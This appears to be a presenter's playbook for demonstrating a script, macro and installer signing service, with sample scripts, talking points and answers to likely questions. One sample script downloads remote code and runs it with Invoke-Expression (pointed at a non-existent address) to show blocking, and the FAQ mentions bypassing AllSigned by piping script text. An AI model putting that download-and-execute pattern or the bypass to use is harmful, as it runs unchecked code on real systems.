# Before you start

## What the audience will see

In 15 minutes, you'll show a harmless script signed automatically, a dangerous one blocked, and a risky one approved by a second person. Then you'll show the signature breaking when the script changes, and the log of everything that happened.

Two optional extras, for Office macros and for installers, take about three minutes each.

![A script's journey, and who does what](diagrams/journey.png)

## Set up, the day before

| Need | Detail |
|---|---|
| Two accounts | One with **Submitter**, one with **Approver** and **Administrator**. Nobody can approve their own script, so one isn't enough |
| Two browser windows | One signed in as each person. Use separate profiles, so they don't sign each other out |
| Three scripts | Save the ones below on your desktop |
| A Windows computer | One that trusts the test certificate and runs only signed scripts (`AllSigned`, set by Group Policy), with PowerShell open in your downloads folder. If you don't have one, use the backup plan |
| Network | Check that you can reach the site from the room you'll present in |

**Harmless.** Save as `Get-LargeFiles.ps1`:

```powershell
# Lists the ten largest files in a folder
param([string]$Path = ".")
Get-ChildItem $Path -File -Recurse |
  Sort-Object Length -Descending |
  Select-Object -First 10 Name, Length
```

**Risky.** Save as `Restart-PrintSpooler.ps1`:

```powershell
# Restarts the print service when jobs get stuck
Restart-Service -Name Spooler
Write-Output "The print service has been restarted"
```

**Dangerous.** Save as `Get-Update.ps1`. It's safe to have, because the address doesn't exist:

```powershell
# Gets the latest update
Invoke-Expression (Invoke-WebRequest "https://example.invalid/update.ps1").Content
```

## On the day

1. Check that your demonstration site signs plain scripts without a reviewer. New sites start with a person reading everything, so you may need SOP 22 to choose `plain`.
1. Upload the harmless script 10 minutes early, so you have a finished one ready. If you're showing an installer, upload that then too.
2. Sign in to both windows again. Sessions last up to an hour.
3. Close anything private. The audit log and **Users** page show real names.

# The 15-minute demonstration

## Minute 0 to 2: the problem

::: say
"PowerShell is how we run a lot of our IT. It's also a favourite of attackers, because it's on every Windows computer. Right now, a computer can't tell a script we wrote from one an attacker wrote. This fixes that."
:::

Show the **Overview** page as the script author.

![Overview](images/overview-author.png)

## Minute 2 to 5: upload three scripts

1. Open **Scripts**.
2. Drag in all three files at once. Type `CHG0012345` as the ticket number.
3. Choose **Check and sign**.

::: say
"I'm the author. I've just uploaded three scripts. Each one is being scanned for malware, read by a set of rules, then run inside a sealed computer with no network. That computer is deleted afterwards."
:::

While it runs, open the script you uploaded earlier.

## Minute 5 to 7: the harmless one is signed

![Signed automatically](images/signed.png)

::: say
"This one only reads and prints, so it was signed on its own. Nobody had to wait for anybody. My original hasn't changed. I download this copy and use it."
:::

## Minute 7 to 9: the dangerous one is blocked

Open `Get-Update.ps1`.

![Blocked, with the line that caused it](images/blocked.png)

::: say
"This one downloads code and runs it. Nobody could check what it would really do, because that can change after we've looked. It's blocked. An administrator can't override it, and neither can I. But it tells me which line, and how to fix it."
:::

## Minute 9 to 12: the risky one needs a second person

1. Open `Restart-PrintSpooler.ps1` as the author. Point out that there's no approve button.
2. Switch to the reviewer's window and open **Approvals**.
3. Choose the script. Show the finding, then the source.

![The reviewer's view](images/review.png)

::: say
"Restarting a service isn't wrong, but a person should look. It can't be the author. If I reject it, I have to say why, and the author sees my reason and my name."
:::

4. Choose **Approve this script**. It's signed in a few seconds.

## Minute 12 to 14: break the seal

On the Windows computer:

1. Check the signed copy:

   ```powershell
   Get-AuthenticodeSignature ".\Get-LargeFiles.ps1"
   ```

   It says `Valid`.
2. Open the file, add a space to the comment, and save it.
3. Run the same command again. It says `HashMismatch`.
4. Try to run it. Windows refuses.

![Windows refuses a script that changed after it was signed. Below it is one that was never signed](../proof/group-policy/check-broken.png)

::: say
"I added one space. Windows noticed, and it won't run this now."
:::

## Minute 14 to 15: the record

Open **Audit log** as the administrator.

![Everything that just happened](images/audit-log.png)

::: say
"Everything we just did is here: who uploaded, what the checks said, who approved and when. Entries are linked, so a change shows when you compare it with the copy that goes to your security team in Sentinel."
:::

## Three more minutes: Office macros

Add this if your audience uses macros and signing them is turned on at your site. The day before, make a workbook with a macro in it and save it as `.xlsm`. This one saves the sheet as a PDF:

```vb
Sub SaveReport()
    ActiveSheet.ExportAsFixedFormat xlTypePDF, ThisWorkbook.Path & "\Report.pdf"
End Sub
```

1. As the author, upload the workbook. Point out that every Office file goes to a reviewer, even when the checks find nothing.
2. As the reviewer, open it from **Approvals**. Show the finding, the list of macros and the code.

   ![What the checks found, and the macros in the workbook](images/macro-findings.png){.part}

3. Choose **Approve these macros**. Show that the signed file is ready.
4. If you have a Windows computer set up with SOP 19, open your original, and the macro doesn't run. Then open the signed copy, and it does. Clear the signed copy's download mark first: right-click it, choose **Properties**, tick **Unblock** and choose **OK**.

::: say
"Macros are how a lot of attacks arrive, and most people can't see what's inside one. Brigalow opens the workbook up, points out the risky parts and shows a reviewer every line. Then it signs the macros and forms, not the rest of the workbook."
:::

Practise step 4 on the same computer first. We've tested it with Office 2024, and with Excel in Microsoft 365 Apps.

## Three more minutes: an installer

Add this if your audience installs software from suppliers or builds its own, and signing programs is turned on at your site.

The day before, find an unsigned `.msi`. One your own team built is best. Upload it before the demonstration starts, because Brigalow checks an installer by itself and your scripts would have to wait.

1. As the author, open **Scripts** and point to **Where did it come from?** Brigalow won't accept a program or installer without an answer.
2. As the reviewer, open the installer from **Approvals**. Show what the uploader said, then what the checks found and what the installer would do.

   ![What the checks found, and what the installer would do](images/program-findings.png){.part}

3. Choose **Reject this installer** and give a reason, or approve it if you've really checked it.
4. Show this picture of one that was blocked.

   ![An installer blocked for starting PowerShell with a hidden command](images/program-blocked.png){.part}

::: say
"Nobody can read a finished program, so a person decides on every one. Brigalow asks where it came from, and shows the reviewer every command the installer would run. This one hid a command, so it was blocked, and nobody can override that."
:::

If someone asks what happens on the computer, say that Windows runs unsigned programs until you turn on App Control. *How Script Signing Works*, part 4, has the pictures.

# If something goes wrong

| Problem | What to do |
|---|---|
| The checks are slow | Keep talking about the sandbox, and use the script you uploaded earlier |
| A script couldn't finish | Say so: "The checks didn't finish, so it wasn't signed. It never signs by default." Then use the earlier one |
| Sign-in fails | Use the pictures in this document |
| No Windows computer | Show the results in *How Script Signing Works*, part 4, or the pictures in *Test Evidence*. They're real |
| You're asked something you don't know | Write it down and follow up. Don't guess about security |

# Questions they'll ask

**Has it been tested?**
Yes, from start to finish on a real Azure site. We used it with five test accounts on five Windows Server 2025 computers, to upload, review, sign, share and run scripts, a workbook, a program and an installer. All 431 log entries reached Microsoft Sentinel unchanged. We've also practised restoring the database. *Test Evidence* has the results.

Signed files also worked on Windows 11 and in PowerShell 7.6. Macros ran in Office 2024, and in Excel in Microsoft 365 Apps. We haven't finished testing Word and PowerPoint there, and we haven't tested heavy use. Nobody outside the project has tested its security yet, so arrange that before you rely on it.

**Is it certified?**
No. Brigalow isn't certified under any scheme, and hasn't had an outside security test. Your assessor decides whether it suits you.

**Where does our data go?**
Everything runs in your own Azure subscription, in an Australian region. If you turn on timestamps, a fingerprint goes to an outside service. Your files never do.

**Does signed mean safe?**
It means the file passed the checks or a named person accepted it, and nobody has changed it since. That's a lot better than today, but it isn't a guarantee.

**Can someone get around it?**
Signing doesn't stop unsigned files. Windows does, once you turn on two settings. `AllSigned` refuses unsigned scripts, but someone can still get past it on purpose by piping a script's text into PowerShell. App Control takes away most of what that script can do, and blocks unsigned programs. We tested both, and we recommend using both. Set `AllSigned` with Group Policy, because it's easier to get past when it's set on each computer.

**What happens if it goes down?**
Files that are already signed keep working, because computers check signatures by themselves. You can't sign new ones until it's back.

**Can it sign Office macros?**
Yes, if you turn it on. It takes current Word, Excel and PowerPoint files, and a person reads every macro before it's signed. Signed macros ran in Excel, Word and PowerPoint 2024 with the strictest settings, and unsigned ones didn't. Excel in Microsoft 365 Apps did the same. If you use another version, test it first.

**Can it sign programs and installers?**
Yes, if you turn it on. It takes `.exe`, `.dll`, `.ocx` and `.msi` files up to 50 MB, and a person decides on every one. It won't sign drivers, or files someone else has already signed.

**Does it run macros and programs to see what they do?**
No. It runs only scripts. It scans the others for malware and points out risks. A reviewer can read every line of a macro, and every command an installer runs. For a program, they check where it came from and try it on a spare computer.

**Does it help with ASD Essentials or the Essential Eight?**
Yes, with parts of both, mainly making sure only checked and authorised scripts run. It can help with macros, programs and installers too. It doesn't make you compliant by itself. Section 10 of the *Security* document says what it covers and what you still have to do.

**How does it compare with other products?**
Ask any product the same questions. Where are the keys? Can an administrator override a block? Can I check the audit log without trusting the vendor? Can I read the source code? For Brigalow, the answers are: in an HSM in Australia, no, yes, and yes.

**Can we run it ourselves, without Azure?**
Yes, with your own server, PostgreSQL and an HSM. That takes more setting up, and needs testing with your HSM.

**Does it check files against threat intelligence?**
Yes. It works with any TAXII 2.1 feed, for files, domains, addresses and links. It keeps checking after a file is signed, and stops downloads if something in it is listed later.

**Will it email our approvers?**
Yes, from your own Microsoft 365 mailbox, with reminders. They still have to sign in to approve anything.

**What does it cost to run?**
It uses eight Azure services. The *Azure Deployment Guide*, section 2, lists what each one charges for.

# After the demonstration

1. Send *How Script Signing Works* to everyone who came.
2. Send *Solution Design*, *Security* and *Test Evidence* to anyone who'll assess it. Keep this playbook for yourself.
3. Write down every question you couldn't answer, with a name and a date.
4. Reject or finish anything you left waiting in **Approvals**.
5. If they want to go further, suggest a trial on a test subscription with a handful of their real files.
